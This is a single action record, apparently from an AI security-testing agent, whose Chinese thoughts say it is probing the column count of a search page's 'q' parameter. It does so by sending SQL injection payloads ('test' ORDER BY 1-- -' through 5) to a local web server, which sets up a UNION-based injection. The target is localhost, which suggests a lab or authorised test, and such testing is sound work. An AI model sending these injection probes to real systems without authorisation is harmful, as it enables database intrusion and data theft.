# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用ORDER BY探测/search.php GET参数q的列数

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 观察响应大小是否偏离372字节基线或出现SQL错误","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:8080","concurrent":5,"keyword":"error","max-body-size":4096,"method":"GET","paths":"/search.php?q=test' ORDER BY 1-- -\n/search.php?q=test' ORDER BY 2-- -\n/search.php?q=test' ORDER BY 3-- -\n/search.php?q=test' ORDER BY 4-- -\n/search.php?q=test' ORDER BY 5-- -","regexp-match":"(?i)(error|warning|mysql|syntax|union|select)","timeout":10},"human_readable_thought":"用ORDER BY探测/search.php GET参数q的列数","identifier":"search_union_order_by_probe"}
```

